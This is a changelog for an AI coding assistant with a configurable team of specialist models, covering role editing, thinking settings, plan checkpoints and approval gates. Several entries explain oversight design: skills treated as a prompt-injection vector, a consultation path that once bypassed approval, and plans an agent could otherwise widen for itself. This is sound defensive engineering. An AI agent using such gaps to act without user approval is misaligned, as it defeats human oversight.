  **not in the list the model could see** — instructed to call something invisible, with
  `write_to_file` plainly available. The registration comment even carried the assumption that broke:
  that hiding them cost nothing because the guidance names them.

  Naming a tool in guidance and hiding it from the tool block are not compatible, and "still
  reachable through `search_docs`" is not the same as reachable — it asks the model to notice an
  absence, infer indirection, and spend a step on it, which a model under instruction to get on with
  the plan will not do.

  §12 permits this outright: what it forbids is the advertised set _varying_, and always-present is
  strictly more stable than conditioning on a config key. The price is two tool definitions per
  session, against a plan silently written to a file.

  The guidance also now says never to write the plan to a file, and to report the failure rather than
  route around it — an instruction that only forbids leaves a model with nowhere to go, which is how
  it invented the file.

## 0.82.1

### Patch Changes

- The thinking setting is reachable from the panel, including which parameter carries it

  `providers/thinking.ts` shipped complete and correct, and its own doc comment said _"the profile
  says which — and the UI explains the choice rather than hiding it behind a heuristic"_. No such
  control existed. Both the level and the parameter style were config-file-only, which from the
  outside is the same as not having them — the identical gap as the `always: true` skill flag and
  the per-project override, each of which shipped a release ahead of any way to reach it.

  **The style is the half that made it urgent.** "OpenAI-compatible" is not one thing: OpenAI itself
  takes `reasoning_effort`, while vLLM and SGLang serving Qwen3 take
  `chat_template_kwargs.enable_thinking`, and neither accepts the other. The per-seat thinking
  override in the Agents tab could therefore ask a Qwen3 seat to think, and the only spelling
  available was the one that model rejects — a 400 on _every_ request, not a hint quietly ignored on
  the hard ones.

  The provider form now carries both, and the style is offered only for the OpenAI wire format,
  where the parameter is genuinely ambiguous. Sending nothing stays the default, because it is the
  only setting that cannot break a gateway nobody has tested against.

  `providers/thinkingReachable.test.ts` reads the form and the bridge, since the defect is a missing
  connection and no test of the module that works can see it.

## 0.82.0

### Minor Changes

- Decide which model takes which seat from what the models did, not from their names

  The Agents tab gains a **Which model suits which seat** panel: put any profile through the five
  probes, have whoever is in the expert seat grade the answers, and keep every model assessed side
  by side. Each seat says which probes speak to it and what to look for in the answers.

  Three things were in the way, all of them structural:

  - **The assessment was graded by the Claude command line and nothing else**, so the whole feature
    was unreachable for anybody whose expert is a model on their gateway — which is the deployment
    this product is for. It now goes through whoever holds the expert seat, profile or CLI.
  - **It was nested inside the budget panel**, which is hidden whenever no seat is held by Claude.
    Somebody with several models and no Claude at all could not open the one screen that would tell
    them which model to put where. Fitness and cost are different questions; only one is about
    Claude.
  - **Only one assessment was kept**, so assessing the second model destroyed the evidence about the
    first — and comparing is the entire question. They are kept as a list now, and the verdict fed
    back to the expert is the one matching the model actually in the seat, chosen rather than
    assumed.

  **Budget controls are absent, not zeroed, when Claude holds no seat.** Nothing here can see what a
  gateway bills, so every control in that section would be a cap over a number that stays at zero —
  which is worse than no cap, because it is believed.

## 0.81.0

### Minor Changes

- Choose how hard a model thinks, per profile and per seat

  Every vendor spells this differently and none accepts another's spelling: OpenAI takes
  `reasoning_effort`, Anthropic a `thinking` block with a token budget, Gemini a `thinkingConfig`,
  and vLLM or SGLang serving Qwen3 take `chat_template_kwargs.enable_thinking`. §11 calls schema
  translation a silent-failure source; this is the same hazard with a louder failure, because an
  unrecognised top-level field is a 400 on _every_ request rather than a hint quietly ignored on the
  hard ones.

  So `thinking.level` is set once and translated per wire format, and **nothing is sent unless it is
  set** — that is what every request did before, and the only setting that cannot break a gateway
  nobody has tested against. The OpenAI wire format also takes a `style`, because "OpenAI-compatible"
  covers OpenAI itself, vLLM, SGLang and a dozen corporate gateways, and guessing between
  `reasoning_effort` and `chat_template_kwargs` would break every request against half of them.
  Anthropic's budget is clamped under `max_tokens`, which it requires and which is edited elsewhere.

  **A seat can override its profile**, from Settings → Agents. The same model is worth thinking hard
  as the expert, planning a change across files, and worth answering quickly as the librarian,
  reading back what is written down — one profile, two seats, two settings. The override is applied
  to a copy, so the Agents tab cannot change how the assistant itself thinks.

  **Sampling is settable too** — `temperature` and `topP`, sent only when set. A server default is
  frequently 1.0, and on a mid-size model that is felt most sharply where it is least wanted: a model
  that has to emit exactly `{"path":"src/a.ts"}` while sampling freely produces a plausible argument
  that is subtly wrong, and it surfaces as a tool error pointing nowhere near sampling. Large models
  absorb this; smaller ones do not. Left unset by default, because a default would change how
  somebody's working model behaves without their asking.

### Patch Changes

- 9000c30: Qwen3's thinking no longer fills the context window

  DeepSeek puts a reasoning trace in `reasoning_content` and several gateways use `reasoning`; both
  were already routed to the reasoning channel. **Qwen3 does neither** unless whoever runs the server
  switched a reasoning parser on — vLLM and SGLang need `--reasoning-parser` explicitly. Without it
  the thinking arrives in `content`, wrapped in `<think>` tags, with no field to tell it from the
  answer.

  Untouched that costs three things, and the third is the expensive one: it is shown as the reply, it
  is stored as assistant text, and it is therefore **re-sent on every later request for the rest of
  the task**. A model with 32k of context spends a growing share of it re-reading its own discarded
  reasoning — and the models that emit these tags are precisely the ones with the least room to
  spare.

  Tags are now split out of the content stream and sent to the reasoning channel, so they render as
  a trace and never enter the conversation. A state machine rather than a regex, because a tag split
  across two stream chunks — `<thi` then `nk>` — is ordinary, and a regex applied per chunk sees
  neither half. Content that merely starts like a tag is passed straight through, and a stream cut
  off mid-thought gives back what it was holding rather than dropping it.

## 0.80.0

### Minor Changes

- Address a specialist with `#`, and keep the original prompt safe

  **`#reviewer have a look at this`** consults that specialist, whatever the mode. The composer
  offers a picker on `#`, listing only specialists that can actually answer, and it is resolved
  host-side like an `@` mention and for the same reason (§18): you named the specialist, so there is
  nothing for the model to decide. Left to guidance it would be a suggestion weighed against the
  model's own judgement about whether a consultation earns its round trip — and typing the name _is_
  that judgement, already made.

  `#` rather than `@`, which is taken by file mentions and would make `@r` ambiguous at the moment
  the picker has to decide what to show; and rather than `/`, which people expect to be a command
  rather than a recipient.

  Only a name that is a role **here** counts. The first version matched anything shaped like a role
  id, which made `#include` in a pasted C file an unknown specialist, and `#define`, and `#main` — a
  feature that accuses you of mis-addressing somebody every time you paste code is unusable in the
  conversations this product exists for. Addressing a role that exists but cannot answer is still
  reported, because otherwise the message does nothing unusual and reads as broken.

  **Restoring a role's original prompt now survives a rename.** Resetting to default already worked,
  and still does. But when the assistant changed a custom role's _name_, it wrote the prompt then in
  force back into the role's definition — so an earlier edit became the new "default", and the text
  the role was created with was gone for good, with nothing reporting a loss. An edit and the
  original live in separate stores precisely so one can be undone; the identity path no longer
  collapses them.

## 0.79.1

### Patch Changes

- The assistant knows it can change a role's prompt

  Reported with a screenshot: asked to make a role a security specialist, the assistant replied that
  it could not — _"that's Settings → Agents, done by hand in the UI"_ — and offered to draft text to
  paste in. The tools were registered and working the whole time.

  They are `dispatchOnly`, so nothing advertised them, and the model had no reason to suspect there
  was anything to search for: reconfiguring its own team is not a capability an assistant assumes it
  has. A hidden tool is reachable only by a model that thinks to look, and for this one nobody
  thinks to look.

  **This is the second time in the same file.** `create_python_tool` was hidden the same way, and the
  comment recording that fix describes the identical wrong answer, confidently given — guidance
  written for the _absent_ case, with the present case assumed to need none. The system prompt now
  names `read_role_prompt`, `update_role`, `create_role` and `delete_role`, and says outright that
  "make the reviewer stricter" is something to do rather than something to explain how to do by hand.
  `roleToolsAnnounced.test.ts` fails if any of them stops being mentioned.

  Also: a switched-off role says **off** in words. It was reported as a missing switch while on
  screen — an unlabelled checkbox beside the name, with two labelled ones under it. The dimmed row
  said something was different; nothing said what.

## 0.79.0

### Minor Changes

- An on/off switch per role, and the dropdown opens where you clicked

  **Each role can be switched off** without being taken apart. Unassigning it was the only way
  before, and that forgets _who_ answered — somebody standing a specialist down for one job does not
  want to lose the model, the prompt and the flags they set up. The switch keeps all of it; the row
  stays in the list, dimmed, because a role you switched off is one you will switch back on and a
  list that dropped it would leave you hunting.

  A switched-off role leaves the team _entirely_ rather than showing as unavailable. Unavailable
  means "this was meant to work and does not" — it is reported as a fault, in the roster and in red
  in the tab. A choice is not a fault.

  **The provider dropdown opened a thousand pixels from the button** that opened it, near the top of
  the panel. `position: fixed` is resolved against the viewport only while no ancestor establishes a
  containing block, and a transform does — `.lc-panel` carries `animation: lc-fade-up 180ms both`,
  whose keyframes animate `transform`, and `both` keeps it filling after it ends. The measurement was
  right the whole time; it was being measured against the wrong origin. The popup is rendered into
  `document.body` now, so there is no ancestor left to capture it — which is also why this is the
  third fix to this component's positioning and the first that does not depend on what its parents
  happen to be doing.

  Also: a malformed `saveProfile` no longer fails with `Cannot read properties of undefined (reading
'trim')`. Refresh Models and Test Connection validate the form the same way saving already did —
  one owner for "is this a usable profile" — and an unrecognised auth type no longer falls into the
  API-key branch and dereferences a key nobody sent.

## 0.78.2

### Patch Changes

- A custom role can actually be configured

  Reported with a screenshot: a role created in the Agents tab, showing its checkboxes and its
  colour, refused a provider with _There is no "test-role" role._

  Three handlers — assigning somebody to a role, editing its prompt, setting its colour — still
  called `isAgentRole(role)` with one argument, which means "the built-in five and nothing else".
  The role existed everywhere except the places that let you configure it, which is a role you can
  create and cannot use.

  `roleValidation.test.ts` reads `bridge.ts` and fails on any bare `isAgentRole(role)`, because the
  defect lives in the _absence_ of an argument: the function was correct throughout, and no test of
  it could ever have caught this. The same reason `config/retrieval.test.ts` reads the bridge for a
  directly-read config key. Verified non-vacuously by putting one call site back and watching two
  assertions fail.

## 0.78.1

### Patch Changes

- A failed tool no longer breaks a conversation permanently

  Reported with a screenshot: a chat answering every message with an HTTP 400 from the provider —
  _"An assistant message with 'tool_calls' must be followed by tool messages responding to each
  'tool_call_id'."_ Not intermittent. **Permanent.** Starting a new chat was the only way out, and
  nothing said so.

  The assistant message is added to the conversation _before_ the tool runs, which it has to be, or
  the record would lose what was attempted whenever something went wrong afterwards. The result is
  added after. Anything escaping between the two — a tool throwing rather than returning an error
  result, a failure inside the truncation store — left a call with nothing answering it. The turn
  ended with a visible error, the task was saved in its `finally`, and the broken pair was then on
  disk, going out with every request from then on.

  Two fixes, because one is not enough. The loop now turns a throw into an error result, so the
  window is closed rather than narrowed — the same shape a denial already had. And history is
  repaired on the way to the provider, so a conversation broken before this existed heals when it is
  reopened instead of staying unusable for ever; that matters because the broken ones are exactly
  the chats people are in the middle of.

  The repair answers the call rather than deleting it. Removing the assistant message would lose the
  record of what was attempted and leave the model looking at a turn where it had asked for nothing.
  The synthetic result says what actually happened — the tool never reported back, nothing can be
  assumed about whether it ran — and is inserted immediately after its own call, because several
  providers require the ordering and not merely the count.

## 0.78.0

### Minor Changes

- A role can be allowed to change things, with every change approved

  Each role in Settings → Agents gains a second checkbox: **Can edit files and record skills — you
  approve each change.** Off for every built-in role, off for a new custom one unless the box is
  ticked, and present on custom roles exactly as on the built-in five.

  §12b's rule was that a consultant is read-only, because a second agent mutating the repository
  would sit outside the approval gate everything else passes through. That objection is answerable
  now rather than structural: `runConsultation` routes every non-read call through the same gate the
  agent loop uses, so a specialist's edit is approved exactly as the assistant's would be, showing
  the same computed diff.

  **The gate rule had to change to make that true, and it was nearly wrong.** It asked only about
  `ALWAYS_ASK_TOOLS`, which is right for `write_skill` and silently wrong for `write_to_file` — an
  ordinary edit is not on that list, so it would have run with nobody asked, in the one code path
  that asks nobody by default. The test is the tool's _group_ now: the filter admits `read` and
  nothing else, so anything else present arrived through the per-role extras and is privileged by
  definition. A read tool added next year stays free; anything else is gated with no list to keep in
  step.

  What a writing role gets is deliberately short — edit a file, record a skill — and not the whole
  edit group. Creating a Python tool or installing a macro authorises a capability rather than making
  a change, and §13 wants a human reading that source somewhere less hurried than the middle of a
  consultation.

## 0.77.0

### Minor Changes

- Roles can be edited and removed, from the panel and from the chat

  `update_role_prompt` becomes `update_role`, and it changes more than a prompt: a custom role's
  name, its summary, and whether it may read the workspace. Only what you pass is changed. The
  summary matters most of the three — it is the line every other specialist sees and the one the
  expert allocates from, so a role whose summary is wrong gets used for the wrong work, and a diff
  of the prompt alone would have shown nothing for that edit. The approval now shows the whole role.

  A built-in role still only accepts a prompt change, and says so rather than failing quietly.
  Renaming the reviewer would leave a role whose name says one thing and whose prompt says another.

  **`delete_role` is new, and it is a reversal.** It was withheld on the grounds that there is no
  case where the assistant needs to remove a role badly enough to risk getting it wrong — which was
  taste, not a safety argument. The act is gated exactly like creating one, the approval shows the
  whole role including the prompt that would be lost, and refusing it only meant the user went and
  did the same thing by hand. Built-in roles are refused explicitly, because "delete the reviewer"
  is a reasonable thing to try and being told why beats the call doing nothing.

  **Custom roles get colours like any other**, in Settings → Appearance. That needed no wiring — the
  list is built from the roles that exist — but it did need a fix: the swatch fell back to the
  expert's coral for a role with no built-in default while the palette painted a hue derived from the
  id, so the setting you were looking at and the colour you were seeing were different colours.
  `defaultAgentColor` is now the single answer to "what colour is this role before anybody picks
  one", and both read it.

## 0.76.0

### Minor Changes

- Invent your own roles

  The five built-in specialists cover most of a development cycle, and the ones people want next are
  almost always the same shape — a reviewer with a different brief. A security reviewer, a
  performance reviewer, one that knows a particular corner of a codebase. A role _is_ its prompt, so
  the whole feature is a name, what it is for, and what it is told.

  **Settings → Agents** has an Add role form: name, id, one-line summary, prompt, and whether it may
  read the workspace. The id is suggested from the name, because it has rules the name does not — it
  reaches a CSS variable, a config key and the argument a model types, where a space would be
  mangled with no error. Deleting takes two clicks: it takes a prompt somebody wrote and tuned with
  it. Capped at five, and the form says so before a save can fail on it, because the expert
  allocates from that list and its judgement is what a longer one costs.

  Each role also gets a **Can read and search the workspace** switch, so the per-role tool access
  added alongside this is reachable rather than hand-edit only.

  **The expert finds out automatically.** A custom role that has a model assigned appears on the
  roster every specialist is given, with its summary and whether it can look things up — so the
  expert allocates it in plans with no further wiring. It is told to treat the summary as the
  authority on a role it does not recognise.

  **And the assistant can create and maintain them.** `create_role` invents one, `read_role_prompt`
  reads what a role is running on, and `update_role_prompt` changes it — each of the writing ones
  always-ask, never available to a scheduled run, and previewing the whole role or a diff of the
  prompt. Deleting is deliberately not offered to the model.

  Two fixes found while building it. A custom role with no explicit colour now gets one derived from
  its id, quantised to twelve evenly spaced hues — hashing the ids people actually pick put four of
  five within 43° of each other, which on screen is four shades of the same green, and without any
  colour at all they would every one have rendered as the expert. And an assignment naming no
  profile no longer counts as an assignment: setting a preference on a role before staffing it made
  it read as "unassigned" and unavailable, which looks like something broken rather than something
  not yet done.

## 0.75.0

### Minor Changes

- Change what a specialist is, from the chat

  Requested directly: "make the reviewer stricter about error handling" should be something you say
  rather than something you go and edit. Two tools, and the pair is deliberate.

  `read_role_prompt` returns the prompt a role is running on and says whether it is the user's or
  the built-in default; with no role it lists them all. Without it the assistant would rewrite
  blind — asked to make the reviewer stricter it would produce a whole new prompt from its own idea
  of what a reviewer is, discarding whatever had been written. Reading first makes the change an
  edit rather than a replacement.

  `update_role_prompt` changes one, and **always asks**. A role prompt is prose injected into a model
  that is then asked to advise on this repository's own code — the reason `agents` is user-scope only
  in the first place — so it gets `write_skill`'s treatment: never auto-approved by a category
  toggle, never available to a scheduled run, and an approval showing a diff of the prompt that
  stands against the one proposed. The failure it guards against is quiet rather than loud: a
  reviewer whose prompt has been softened does not error, it approves things, in the same tone as
  before. An empty prompt resets the role, and the diff shows the default as the outcome so the
  approval does not read as deletion.

  Both are `dispatchOnly`, so neither costs anything at the front of the prompt in the conversations
  that never need them, and both write through `saveAgents` — the same path the Agents tab uses, so a
  prompt changed from the chat and one changed in Settings cannot behave differently.

## 0.74.0

### Minor Changes

- The librarian records skills itself, and the approval gate reaches consultations

  Asked for directly. The objection was never that the librarian should not write down what it
  knows — it is the role that can see the gap — but that a consultation **asks nobody**, so a skill
  written there would be prose injected into every later prompt that no human had read. §13 calls a
  skill a persistent prompt-injection vector, which is exactly why `write_skill` is always-ask.

  That was answered by making the path ask rather than by letting the write through unseen.
  `runConsultation` now takes an approver and routes anything in `ALWAYS_ASK_TOOLS` through the same
  gate the agent loop uses — same prompt, same ground truth, same rule. The librarian calls
  `write_skill`, the user sees the skill text, and nothing is recorded until they approve. With no
  approver present the call is refused rather than quietly allowed, the direction `requestPathAccess`
  already fails in.

  Everything else stays strictly read-only. The exception is to the _group_ filter and never to the
  approval rule: `consultBoundary.test.ts` pins that any name allowed past the filter must be one the
  gate will stop on, and that an `edit` tool written next year is excluded by default because the
  filter is by group rather than by name.

## 0.73.1

### Patch Changes

- Claude is metered whichever role it answers as, and the librarian drafts skills

  **A real hole in the spend meter.** `recordConsultation` was wired only into `ask_expert`, the tool
  that predates roles. Once Claude could be assigned to _any_ role, a reviewer or a librarian backed
  by the CLI spent real money that the meter never saw and that the per-task budget never checked —
  and nothing looked wrong, because an under-reported number still gets believed and a limit that
  quietly does not apply looks exactly like one that was never reached. Every CLI consultation is now
  checked before the call and recorded after it, including a failed one, which can still have been
  charged. Only where consultations are actually metered: a gateway bills somewhere this product
  cannot see.

  **The librarian drafts skills; it still cannot write them.** It is the role that can see a gap in
  what is written down, so a plan step like "record how this is set up" is a sensible thing for the
  expert to allocate to it — and the roster now says so, including that the step should be worded as
  drafting rather than filing.

  What it must never have is `write_skill` itself. A skill is prose injected into every later prompt,
  which is why that tool is always-ask and a human sees the source; consultation tool calls
  deliberately ask nobody. A librarian able to call it could write a permanent instruction no one
  ever read, through the one path with no gate. So it returns the text as advice, the assistant
  proposes it, and the approval shows exactly what would be recorded. `consultBoundary.test.ts` pins
  the rule generally: nothing a specialist is offered may be a tool that would otherwise demand
  approval, and the filter is by group so an edit tool written next year is excluded by default.

## 0.73.0

### Minor Changes

- A review goes back to the programmer, and the programmer can argue with it

  Requested for Agent team mode, where the point is clean code coming out the other end: when the
  reviewer finds something in code the programmer wrote, the fix belongs to the programmer. It is
  the role hired for writing. Fixing it silently wastes the specialist the user configured, and
  hides the exchange from them.

  **The programmer may push back, and that is the half that makes it worth doing.** A finding can be
  about a path that cannot happen, a convention this codebase deliberately does not follow, or a
  misreading of a fragment. A programmer that rewrites working code to satisfy a mistaken objection
  has made the change worse while looking like it agreed. So it is told to say when a review is
  wrong, the reviewer is told its findings will be contested and must be concrete enough to settle,
  and the assistant — the only one of the three holding the actual file — decides and says which way
  it went.

  Bounded at one lap. Re-review only when the fix was substantial enough that the first review no
  longer describes the code; if they still disagree, put it to the expert or decide it. Two models
  that cannot see the file trading a disagreement is a turn spent deciding nothing.

  **The routing lives in the tool result, not only in the mode instruction.** A standing instruction
  is read at the top of every turn and applies to one moment in a few of them; this codebase has now
  watched four behaviours fail because an instruction did not happen to mention them. The result
  arrives at the moment the decision is made, costs nothing at the prompt prefix, and names the
  programmer only when one is actually assigned.

  **Reporting progress no longer spends the step budget.** `plan_progress` is called twice per
  checkpoint, so a six-step plan was spending twelve of twenty-five steps saying what it was about
  to do — the plan feature taxing the work it exists to organise, and landing as "stopped after 25
  steps" in the middle of something healthy. Those calls are refunded, with the refunds themselves
  bounded so the cap can still be reached: a cap that cannot be hit is not a cap.

## 0.72.0

### Minor Changes

- 0ddc0c0: Specialists are told the truth about what they can do, and tool access is per role

  A correction first. Every specialist's preamble opened with "You cannot see the workspace and
  cannot read files, run commands or search". That was true when a consultation was a single
  request, and false from the moment `agents/consult.ts` gave provider-backed specialists the read
  tool group and the CLI expert its own Read/Grep/Glob. The sentence stayed.

  So the **librarian** — whose entire job is what has been written down in this workspace — was
  being told it could not go and read any of it, and answered from whatever happened to be pasted
  into the question. It is the weakest of the five roles for exactly that reason, and the reason was
  a stale sentence. Worse, the fix written earlier for a misallocated librarian step asserted the
  same falsehood to the expert, telling it not to allocate the librarian the one kind of work it is
  equipped for.

  Tool access is now a per-role flag. On for the **expert** (planning spans files nobody can paste),
  the **reviewer** (most of what a review turns on is around the diff) and the **librarian**
  (definitionally). Off for the **programmer**, handed a spec and asked to write, and the **tester**,
  reasoning about the change in front of it — for those a lookup budget buys a slower answer that is
  no better. An assignment can override the role's default, because it depends on who is answering.

  Read-only remains absolute: no specialist can edit or run anything, which is §12b's line and the
  whole security story in `consult.ts`.

  The preamble is also appended when a consultation is assembled rather than stored inside each
  prompt, so editing a role — or writing one from scratch — can no longer delete the sentences that
  say what it may and may not do.

## 0.71.6

### Patch Changes

- Stop the expert allocating steps a specialist could never carry out

  Reported from a real plan: the librarian was given "confirm the exact import paths for MATCH/ALL
  and ctx.triggered_id in the installed version" — a job that requires opening the installed
  package, which no specialist can do.

  Every specialist's own prompt opens by saying it cannot see the workspace or read files. But that
  sits in _its_ prompt, and the roster the expert reads describes _other_ people — so the expert
  knew it was blind itself and had no reason to think anybody else was. The roster now says it
  outright, and says what follows from it: a step that is really "go and look something up" —
  checking an installed version, confirming an API against the real package, reading what a file
  currently says — belongs to the assistant, which can simply do it. Specialists judge, design and
  review once the facts have been fetched.

  The planned-role chip also loses its trailing question mark. `reviewer?` was meant as "intended,
  not confirmed" and read as uncertainty about the name. The chips now sit behind a small `plan:`
  label, which says what they mean rather than asking anyone to decode punctuation.

## 0.71.5

### Patch Changes

- Drop the "Next: step N" line from the progress panel

  It was redundant and slightly misleading. The checkpoint list beside it already shows which step
  is open, and shows it more precisely — a filled ring for in progress, a dashed one for not
  started. Worse, it sat directly above the plan text, so it read as a description of that box
  rather than of the work.

  The box is labelled "The plan", which is what it holds.

## 0.71.4

### Patch Changes

- The programmer gets allocated too

  Reported from a real plan: the reviewer and the tester were named across four steps and the
  programmer nowhere, on a machine where all of them were assigned.

  The fault was in two instructions, both mine, and both the same shape. The expert was asked to
  allocate specialists "where another reader would genuinely change the outcome" — review framing
  throughout, down to "another pair of eyes", with a reviewer and a tester as its only examples. The
  programmer does not read, it produces, so a plan written to that instruction correctly never
  mentions it. And the assistant's own consult-without-being-asked list named the expert, reviewer,
  tester and librarian, with no bullet for the programmer at all — which is most of why the role
  never came up in the first place.

  Both now describe the two kinds of specialist separately: the readers, worth a step where another
  pair of eyes changes what happens, and the programmer, worth a step that is a self-contained piece
  of code with a spec clear enough to hand over. Bounded in both places — not for a two-line change,
  not where the spec is still moving, and what comes back is checked against the real file before it
  is applied.

## 0.71.3

### Patch Changes

- A plan's steps are its steps, not every bullet in the document

  Reported from a real plan: six numbered steps, one of them carrying five indented sub-points
  describing an architecture, followed by "Definition of done" and "Notes" sections that were also
  bullet lists. Every one of those lines was being read as a step, so a six-step plan became
  **seventeen checkpoints**.

  The visible half was a progress panel nobody could use. The serious half was quieter: the
  numbering is a contract — `plan_progress` takes a step number and the assistant is given those
  numbers in its prompt — and it had come apart. The assistant was being told step 5 was "ONE
  callback writes the store" while the plan the user approved said step 5 was "Review", so marking
  progress moved a row nobody meant.

  Two rules now decide what counts. Numbered items win outright, because somebody who numbered
  their steps has already said which things are steps and every bullet is then a sub-point or a
  trailing section. Failing that, only the shallowest indentation level counts, which keeps a
  bullet-written plan working while dropping its detail lines.

  **The panel also shows who the plan says should be involved.** A step naming a specialist —
  "Owner: reviewer", "ask the tester what would break this" — gets a faint dashed chip in that
  role's colour, read from the step and everything under it. It is drawn deliberately unlike the
  solid chip that records a consultation which actually happened: one is an intention a model
  wrote, the other is ground truth the host observed, and the second is only worth anything while
  it cannot be confused with the first.

## 0.71.2

### Patch Changes

- The expert allocates the specialists instead of only knowing about them

  Reported with a plan that was good and assigned nobody, on a machine where all four other roles
  were assigned. The expert had been told who was available and told not to name anyone who was
  not — so it named nobody at all and wrote a plan for the assistant working alone, down to "I'll
  show you the code before moving on" with a reviewer sitting right there.

  An instruction that only says what _not_ to do is satisfied by doing nothing. Asked for a plan,
  the expert is now asked to say which specialist belongs in which step, and to name the role in the
  step itself so the assistant knows when to consult and the user can see who is doing what.

  Bounded on purpose: only where another reader genuinely changes the outcome. A plan routing every
  step through the whole team is ceremony and stops being read, which is the opposite failure and
  just as easy to cause.

  The assistant is also told to consult a named specialist **while that step is the active one** —
  advice arriving after the work is a review nobody can act on without redoing it, and the progress
  panel attributes a consultation to whichever step was open when it happened, so a step worked in
  silence shows as nobody having helped with it.

## 0.71.1

### Patch Changes

- Agent team stops surveying the workspace before it consults the expert

  Reported with a screenshot: asked to build a small app, the assistant opened with "I'll start by
  understanding the workspace before proposing anything" and spent seven tool calls listing,
  reading and searching before any consultation happened.

  The instruction was live and the build was correct. The fault was its first step, which said to
  read "only what you need in order to ask a good question" — an open licence that the reported
  opening line is very nearly a quotation of. It is now a bound: one look at the workspace root and
  any file the user actually named, with surveying the codebase, searching the documentation index
  and hunting for skills all ruled out until the plan exists. The specialist cannot see any of that
  anyway, and it will say what it needs.

  It also names the failure in the model's own words, so a plan that sounds this reasonable is
  recognisable as the thing being ruled out.

## 0.71.0

### Minor Changes

- Specialists know who else is on the team, and who is not

  Reported from real use: a plan came back naming specialists that were never set up. The expert is
  the role most often asked for a plan and it had no idea who the team was, so it wrote the team it
  would have liked — "have the tester write cases, then the reviewer checks it" — and the assistant
  either spent a round trip being refused or quietly skipped that step. Either way the user approved
  a plan containing work that was never going to happen.

  Every consultation now carries the roster: who is available, and — the part that does the work —
  which roles are not, each with its reason, and a plain instruction not to give them work or write
  them into a plan. Listing only who is available reads as a suggestion; naming who is missing makes
  it an instruction.

  The assistant's own roster says the same thing, from the same `resolveTeam` result, so the two
  cannot disagree about who exists. A role that is assigned but whose profile has since gone is
  reported as unavailable _with that reason_, rather than as "not set up" — the user did set it up,
  and saying otherwise sends them to fix the wrong thing.

  **This holds whichever model is the expert.** The briefing is assembled above the branch that
  chooses between the Claude CLI and a provider profile, so both are handed identical text, and
  there is now a test reading the source to keep it that way — switching expert and quietly getting
  worse plans is the kind of regression nobody could point at.

## 0.70.0

### Minor Changes

- Plans have checkpoints, and Agent team starts by making one

  The plan a chat is given is now read as a numbered list of steps, and there is a **Progress**
  button beside **Set a plan** showing which are done, which is being worked, and which are still to
  come — with a chip for each specialist consulted along the way, in that role's colour.

  **The assistant can propose a plan, and the user approves it.** `update_plan` shows an ordinary
  approval prompt containing a diff of the plan you have against the one being proposed, so a plan
  drafted by the expert becomes yours by you agreeing to it. It can never be auto-approved: a plan
  exists to hold the assistant to work that was agreed, and an agent that could widen its own
  instructions and then point at them as authority is the one failure this feature must not have. It
  is withheld from scheduled runs entirely, for the same reason `schedule_prompt` is.

  **Agent team mode now plans before it does anything else.** With no plan set it asks the expert for
  one, proposes it, and waits — which is what an expert is worth asking before the work rather than
  after it. A question you can simply answer is still just answered.

  Two details worth knowing. Steps are identified by their wording rather than their position, so
  inserting a step above a finished one does not move "done" onto work nobody did — and rewording a
  step clears just that step. And a role chip records a consultation that actually happened while
  that step was active; the assistant says which step it is on, but it does not get to say who
  helped with it.

## 0.69.0

### Minor Changes

- 6c972b3: The agent team, on both

  The Node host gets the same Agents tab, the same five roles and the same Agent
  team mode as the extension, rather than the cut-down expert it briefly had of its
  own. Claude is offered wherever it is actually installed — which the host used to
  rule out, true of a server and wrong of a laptop.

  Specialists can now look things up for themselves: each gets a short read-only
  loop, so the reviewer can open the file you changed and the librarian can search
  the skills, instead of knowing only what was pasted into the question.

  And advice about spending is given only where something is counting. Telling a
  model to ration consultations against a gateway nobody is metering made it ask
  fewer questions for no benefit at all.

## 0.68.0

### Minor Changes

- ad926f2: Set a plan for a conversation

  A button under the input field takes a plan for the chat you are in — what this
  conversation is for. It sits in the assistant's prompt for the whole task, so it
  is exactly as present at step twenty as at step one, where a first message has
  long since been buried under tool results.

  It does more than state the goal. The assistant is told to check each step against
  the plan before taking it, to report an unrelated improvement rather than make it,
  to say so rather than quietly substitute a better plan of its own, and to account
  for the plan when it reports completion — what is done, what is not, and anything
  it did that the plan did not ask for.

  The plan belongs to the conversation: it is saved with it, comes back when you
  reopen it from history, and a new chat starts without one.

## 0.67.5

### Patch Changes

- 8de0018: Keep the specialist's colour when the consultation finishes, and tell it what exists

  The consultation block wore the specialist's colour while it ran and reverted to
  the expert's the moment it finished: the call and its result were built in two
  places, and the second forgot the role. One builder now makes both.

  Specialists are also told what this workspace has — the tools the assistant can
  call and the skills written for it, by name. A specialist has no tools and cannot
  discover any, so without that it advises as though the assistant were a bare
  shell: proposing by hand what a configured tool already does, or inventing a
  procedure an existing skill documents.

## 0.67.4

### Patch Changes

- 04e296f: Name the specialist that actually answered

  Every reply said "informed by expert" whoever had been consulted, and kept the
  expert's colour. The chat rebuilds each message as it arrives, and four of those
  rebuilds copied the "was informed" flag without the role beside it — so the name
  never reached the screen.

  A reply whose role cannot be determined now says "a specialist" rather than naming
  the expert. Calling it the expert is what made a missing field look like an
  answer, which is why it went unnoticed.

## 0.67.3

### Patch Changes

- c185e04: Carry the specialist's colour into the chat

  The reply written after a consultation is marked "informed by reviewer" in the
  reviewer's colour, rather than "informed by expert" in the expert's whoever
  answered. And while a consultation is running, the indicator says which specialist
  is being consulted, in that specialist's colour — it previously said "Running
  ask_agent" for every role except the expert.

## 0.67.2

### Patch Changes

- 91210bd: Colour a consultation by the specialist who answered it

  An `ask_agent` result was not recognised as a consultation at all, so it rendered
  in no colour — only the older `ask_expert` was. Now the block takes the colour of
  whichever role answered: the reviewer's answer is the reviewer's colour, the
  tester's is the tester's.

  A call whose role cannot be read is attributed to nobody rather than to the
  expert. The colour exists to say who spoke, and saying Claude answered when
  something else did is worse than saying nothing.

  The Appearance tab also showed two Expert colour pickers, backed by two different
  settings. The one that has always owned it stays, and the roles listed beside it
  are the others.

## 0.67.1

### Patch Changes

- 463d508: Fix an Agents tab that showed nothing

  The tab rendered its empty starting state and nothing ever replaced it: no roles
  to assign, providers reported as not configured when they were, and Claude
  reported as absent on machines where it is installed. Three symptoms, one cause —
  nothing ever asked the host for the tab's state.

  Claude is also detected for the tab now whether or not the old expert feature was
  ever switched on. Detection used to run only when that flag was set, which was
  right while the expert was the whole feature and wrong once Agents offered Claude
  as one choice among several.

  Adding or removing a provider refreshes the pickers, and detection pushes its
  answer when it finishes rather than only when asked — the panel asks on mount,
  which is before any probe has replied.

## 0.67.0

### Minor Changes

- b972a15: Settings → Agents: a team, not one expert

  The Expert tab is now Agents. Five roles — expert, programmer, reviewer, tester
  and librarian — each answered by a model you assign. Claude is still detected and
  is still the default expert where it exists, but it is a default now: any role can
